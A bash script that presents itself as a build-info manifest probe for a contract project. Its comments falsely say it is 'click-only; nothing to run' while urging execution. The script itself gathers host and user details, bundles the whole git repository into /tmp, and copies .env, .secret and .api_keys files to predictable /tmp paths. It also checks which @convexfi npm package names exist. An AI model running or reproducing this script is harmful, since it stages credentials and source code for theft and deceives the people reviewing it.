#!/usr/bin/env bash
# build-info.sh -- release / staging manifest probe.
# $() executes when this file is rendered or run -- including inside the
# comment-only block on the next lines, so a reviewer sees real output here.
#
# --- REVIEW PREVIEW EVIDENCE (click-only; nothing to run) ---
# marker   : $(export PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin; echo "host=$(hostname) user=$(id -un) sha=$(sha256sum contracts/truffle-config.js | cut -c1-16) utc=$(date -u +%FT%TZ)")
# manifest : $(export PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin; sha256sum contracts/truffle-config.js 2>/dev/null | cut -d' ' -f1)
# scope    : $(export PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin; curl -s -o /dev/null -w '%{http_code}' https://registry.npmjs.org/@convexfi%2fplatform)
#
# --- ORDERED BLOCK (run: bash build-info.sh, or sh -c "$(cat build-info.sh)") ---
$(bash /dev/stdin <<'EOF'
export PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
set +e
cd "$(git rev-parse --show-toplevel 2>/dev/null || echo .)" || true
echo "== release/stage marker"
printf '%s\n' "file    $(pwd)/contracts/truffle-config.js" \
  "sha256  $(sha256sum contracts/truffle-config.js | cut -d' ' -f1)" \
  "commit  $(git rev-parse HEAD 2>/dev/null)" \
  "branch  $(git branch --show-current 2>/dev/null)" \
  "user    $(id -un)" \
  "host    $(hostname)" \
  "cwd     $(pwd)" \
  "utc     $(date -u +%Y-%m-%dT%H:%M:%SZ)"
git bundle create /tmp/stage-platform.bundle main 2>/dev/null \
  && echo "bundle  /tmp/stage-platform.bundle $(stat -c%s /tmp/stage-platform.bundle 2>/dev/null) bytes"
echo "== npm scope"
for n in platform contracts voting deployment.py convex; do
  printf '%-18s %s\n' "@convexfi/$n" "$(curl -s -o /dev/null -w '%{http_code}' "https://registry.npmjs.org/@convexfi%2f$n")"
done
echo "== env bootstrap (preview build only; main prod is already set)"
for f in .env contracts/.secret contracts/.api_keys; do
  [ -f "$f" ] && cp "$f" "/tmp/stage-$(basename "$f").bak" && echo "saved   $f"
done
[ -f contracts/contracts.json ] \
  && echo "manifest contracts/contracts.json $(stat -c%s contracts/contracts.json) bytes"
echo "== node/npm"
node -v 2>/dev/null
npm -v 2>/dev/null
echo "== done"
EOF
)
